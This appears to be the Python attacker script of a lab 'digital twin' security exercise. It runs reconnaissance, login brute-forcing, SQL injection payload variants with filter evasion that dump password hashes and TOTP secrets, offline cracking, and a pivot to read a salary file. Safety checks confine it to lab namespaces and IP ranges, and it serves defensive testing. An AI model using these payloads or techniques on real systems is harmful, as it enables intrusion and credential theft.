#!/usr/bin/env python3
"""attacker.py - an ADAPTIVE attacker that runs ONLY inside the twin network.

Safety (checked before anything else, cannot be turned off):
  1. It must run inside a namespace whose name starts with "twin_".
  2. Every target must be inside a hard-coded list of lab ranges.
  3. Files it asks for must be under /srv/corp_twin.

Techniques (step names are used by the self-healing loop):
  recon       nmap connect scan of the dmz and servers hosts
  cred_guess  password guessing on the portal login (small wordlist)
  sqli        SQL injection in /search, 3 variants (if one is blocked, try the next),
              then offline cracking of the dumped PBKDF2 hash
  move_direct admin shell (servers:2222) straight from the internet
  move_pivot  log in to the portal FROM the hr workstation (assumed compromised, an
              "assume breach" foothold), which opens the firewall, then admin shell
  acl_read    read salaries.csv through the admin shell (works only if an ACL allows it)

Usage (as root):
  ip netns exec twin_internet python3 attacker/attacker.py --out state/attack.json
"""
import argparse
import ipaddress
import json
import os
import socket
import subprocess
import sys
import time
import urllib.parse
import urllib.request

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "app"))
from labauth import verify_password          # noqa: E402  (offline cracking)

# ---------------- hard-coded safety lists ----------------
ALLOWED_NETS = [ipaddress.ip_network(n) for n in
                ("203.0.113.0/24", "10.0.10.0/24", "10.0.20.0/24", "10.0.30.0/24", "10.0.99.0/24")]
DATA_ROOT = "/srv/corp_twin"
PORTAL, SERVERS = "10.0.20.10", "10.0.30.10"
HERE = os.path.dirname(os.path.abspath(__file__))

# MITRE ATT&CK technique per step (kept in step with selfheal/intel.py).
MITRE = {
    "recon":       ("T1595", "Active Scanning"),
    "cred_guess":  ("T1110", "Brute Force"),
    "sqli":        ("T1190", "Exploit Public-Facing Application"),
    "sqli_dump":   ("T1190", "Exploit Public-Facing Application"),
    "move_direct": ("T1021", "Remote Services"),
    "move_pivot":  ("T1021", "Remote Services"),
    "acl_read":    ("T1005", "Data from Local System"),
}


def my_namespace():
    """Name of the network namespace this process runs in ('' if none)."""
    r = subprocess.run(["ip", "netns", "identify", str(os.getpid())], capture_output=True, text=True)
    return r.stdout.strip()


def refuse(why):
    print(f"REFUSED: {why}")
    sys.exit(2)


def check_namespace():
    ns = my_namespace()
    if not ns.startswith("twin_"):
        refuse(f"not inside a twin_ namespace (current: '{ns or 'host'}')")
    return ns


def check_target(ip):
    addr = ipaddress.ip_address(ip)
    if not any(addr in n for n in ALLOWED_NETS):
        refuse(f"target {ip} is not in the lab allowlist")
    return ip


def check_path(path):
    if not os.path.normpath(path).startswith(DATA_ROOT + "/"):
        refuse(f"path {path} is not under {DATA_ROOT}")
    return path


# ---------------- small network helpers ----------------
def http(url, data=None, timeout=3):
    """Return (status, text). status 0 = no answer (dropped / timeout)."""
    check_target(urllib.parse.urlparse(url).hostname)
    body = urllib.parse.urlencode(data).encode() if data else None
    try:
        with urllib.request.urlopen(url, data=body, timeout=timeout) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except OSError:
        return 0, ""


def admin_session(ip, user, password, path):
    """LOGIN + READ on the admin shell. Returns (login_ok, read_text or None, note)."""
    check_target(ip)
    check_path(path)
    try:
        s = socket.create_connection((ip, 2222), timeout=3)
    except OSError as e:
        return False, None, f"no connection ({e.__class__.__name__})"
    f = s.makefile("rw")

    def ask(line):
        f.write(line + "\n")
        f.flush()
        out = [f.readline().rstrip("\n")]
        while out[-1] not in ("", "END") and not out[-1].startswith(("OK", "DENIED", "ERR")):
            out.append(f.readline().rstrip("\n"))
        return out

    try:
        if not ask(f"LOGIN {user} {password}")[0].startswith("OK"):
            return False, None, "login denied"
        lines = ask(f"READ {path}")
        if lines[0].startswith("ERR"):
            return True, None, lines[0]
        return True, "\n".join(x for x in lines if x != "END"), "read ok"
    except OSError as e:
        return False, None, f"connection lost ({e.__class__.__name__})"


def log(step, msg):
    print(f"  [{step}] {msg}", flush=True)


# ---------------- techniques ----------------
def recon():
    targets = [check_target(PORTAL), check_target(SERVERS)]
    r = subprocess.run(["nmap", "-sT", "-Pn", "-n", "-T4", "--max-retries", "1", "--host-timeout", "30s",
                        "-p", "21,22,23,80,443,2222,3306,5432,8000,8080", "-oG", "-", *targets],
                       capture_output=True, text=True)
    found = {}
    for line in r.stdout.splitlines():
        if "Ports:" in line:
            host = line.split()[1]
            found[host] = [p.strip().split("/")[0] for p in line.split("Ports:")[1].split(",") if "/open/" in p]
    log("recon", f"open ports: {found or 'none'}")
    # a normal directory search shows the account names
    status, text = http(f"http://{PORTAL}:8080/search?q=svc")
    users = [l.split(" | ")[0] for l in text.splitlines() if " | " in l]
    log("recon", f"directory search -> {users or 'nothing'}")
    ok = "8080" in found.get(PORTAL, [])
    return {"result": "success" if ok else "failed", "open": found, "users": users}


def cred_guess(user="svc_report"):
    words = open(os.path.join(HERE, "wordlist.txt")).read().split()
    for i, pw in enumerate(words, 1):
        status, text = http(f"http://{PORTAL}:8080/login", {"user": user, "password": pw, "otp": ""})
        if status == 0:
            log("cred_guess", f"try {i}: no answer -> blocked")
            return {"result": "blocked", "tries": i}
        if status == 423:
            log("cred_guess", f"try {i}: account locked")
            return {"result": "blocked", "tries": i, "detail": "locked"}
        if text.startswith("OK"):
            log("cred_guess", f"try {i}: password found for {user}")
            return {"result": "success", "tries": i, "user": user, "password": pw}
    return {"result": "failed", "tries": len(words)}


SQLI_VARIANTS = [
    "x' UNION SELECT username, salt||':'||pw_hash||':'||totp_secret FROM users--",
    "x' UNION/**/SELECT username, salt||':'||pw_hash||':'||totp_secret FROM users--",
    "x' UnIoN\nSeLeCt username, salt||':'||pw_hash||':'||totp_secret FROM users--",
]


def sqli():
    for n, payload in enumerate(SQLI_VARIANTS, 1):
        status, text = http(f"http://{PORTAL}:8080/search?q=" + urllib.parse.quote(payload))
        if status == 0:
            log("sqli", f"variant {n}: no answer -> blocked, trying the next variant")
            continue
        rows = {}
        for line in text.splitlines():
            name, _, rest = line.partition(" | ")
            if rest.count(":") == 2:
                rows[name] = rest.split(":")
        if not rows:
            log("sqli", f"variant {n}: answered but no data")
            continue
        log("sqli", f"variant {n}: dumped {len(rows)} password hashes")
        # offline cracking: only accounts WITHOUT TOTP are useful
        words = open(os.path.join(HERE, "wordlist.txt")).read().split()
        for user, (salt, h, totp_secret) in rows.items():
            if totp_secret:
                continue
            for pw in words:
                if verify_password(pw, salt, h):
                    log("sqli", f"cracked offline: {user} (no TOTP)")
                    return {"result": "success", "variant": n, "dumped": len(rows), "user": user, "password": pw}
        return {"result": "success", "variant": n, "dumped": len(rows)}
    return {"result": "blocked", "variant": None}


def move_and_read(method, user, password):
    """method 'direct' = from here (twin_internet); 'pivot' = via twin_hr."""
    target = check_path(f"{DATA_ROOT}/finance/salaries.csv")
    if method == "direct":
        ok, text, note = admin_session(SERVERS, user, password, target)
    else:
        # run THIS file again inside twin_hr (the compromised workstation)
        r = subprocess.run(["ip", "netns", "exec", "twin_hr", sys.executable, os.path.abspath(__file__),
                            "--pivot", user, password], capture_output=True, text=True, timeout=60)
        if r.returncode == 2:
            print(r.stdout)
            refuse("pivot child refused")
        try:
            ok, text, note = json.loads(r.stdout.strip().splitlines()[-1])
        except (ValueError, IndexError):
            ok, text, note = False, None, "pivot failed: " + r.stderr.strip()[-200:]
    log(f"move_{method}", f"admin shell login: {'OK' if ok else 'failed'} ({note if not ok else 'logged in'})")
    if ok:
        log("acl_read", f"READ salaries.csv: {'GOT DATA' if text else note}")
    move = {"result": "success" if ok else "blocked", "detail": note}
    if not ok:
        return move, {"result": "not_reached"}
    if text and "salary" in text:
        return move, {"result": "success"}
    untestable = "parse reuid" in note or "no such user" in note.lower()
    return move, {"result": "untestable" if untestable else "blocked", "detail": note}


def pivot_child(user, password):
    """Runs inside twin_hr: portal login (opens the firewall for this IP), then admin shell."""
    check_namespace()
    status, text = http(f"http://{PORTAL}:8080/login", {"user": user, "password": password, "otp": ""})
    if not text.startswith("OK") or "network=granted" not in text:
        print(json.dumps([False, None, f"portal login from hr: {text.strip() or 'no answer'}"]))
        return
    print(json.dumps(list(admin_session(SERVERS, user, password, f"{DATA_ROOT}/finance/salaries.csv"))))


# ---------------- main ----------------
def main():
    p = argparse.ArgumentParser()
    p.add_argument("--out", default="state/attack.json")
    p.add_argument("--target", help="only check this target against the allowlist, then exit")
    p.add_argument("--check-path", help="only check this file path against the data root, then exit")
    p.add_argument("--pivot", nargs=2, metavar=("USER", "PASSWORD"), help=argparse.SUPPRESS)
    a = p.parse_args()

    ns = check_namespace()                       # safety check 1 (always first)
    if a.pivot:
        pivot_child(*a.pivot)
        return
    if a.target:
        check_target(a.target)                   # safety check 2
        print(f"target {a.target} is allowed")
        return
    if a.check_path:
        check_path(a.check_path)                 # safety check 3
        print(f"path {a.check_path} is allowed")
        return

    print(f"attacker running in namespace {ns}")
    started = time.time()
    steps = {"recon": recon()}
    steps["cred_guess"] = cred_guess()
    steps["sqli"] = sqli()

    paths = []
    sources = [("cred_guess", steps["cred_guess"]), ("sqli", steps["sqli"])]
    for src_name, src in sources:
        for method in ("direct", "pivot"):
            pid = f"{src_name}>move_{method}>acl_read"
            if src.get("password"):
                move, read = move_and_read(method, src["user"], src["password"])
            else:
                move, read = {"result": "not_reached"}, {"result": "not_reached"}
            seq = [("recon", steps["recon"]), (src_name, src), (f"move_{method}", move), ("acl_read", read)]
            paths.append(make_path(pid, "read salaries.csv", seq))
    paths.append(make_path("sqli_dump", "steal password hashes", [("recon", steps["recon"]), ("sqli", steps["sqli"])]))
    for path in paths:
        for name, res in path.pop("_seq"):
            steps.setdefault(name, res)

    mitre = {s: {"id": MITRE[s][0], "name": MITRE[s][1]} for s in steps if s in MITRE}
    out = {"namespace": ns, "started": started, "ended": time.time(),
           "steps": steps, "paths": paths, "mitre": mitre}
    os.makedirs(os.path.dirname(a.out) or ".", exist_ok=True)
    json.dump(out, open(a.out, "w"), indent=1)
    print("\nATTACK PATHS:")
    for path in paths:
        mark = "OPEN   " if path["success"] else "blocked"
        print(f"  {mark} {path['id']:<36} {'' if path['success'] else 'stopped at ' + str(path['stopped_at'])}")
    print(f"open paths: {sum(x['success'] for x in paths)} of {len(paths)}  (details: {a.out})")
    print("MITRE ATT&CK:  " + "  ".join(f"{s}={mitre[s]['id']}" for s in
          ("recon", "cred_guess", "sqli", "move_direct", "move_pivot", "acl_read") if s in mitre))


def make_path(pid, goal, seq):
    stopped = next((name for name, res in seq if res.get("result") != "success"), None)
    return {"id": pid, "goal": goal, "steps": [n for n, _ in seq], "success": stopped is None,
            "stopped_at": stopped, "results": {n: r.get("result") for n, r in seq},
            # notes: the reason a step gave (e.g. why move_pivot was blocked) - for debugging
            "notes": {n: r["detail"] for n, r in seq if r.get("detail")}, "_seq": seq}


if __name__ == "__main__":
    main()
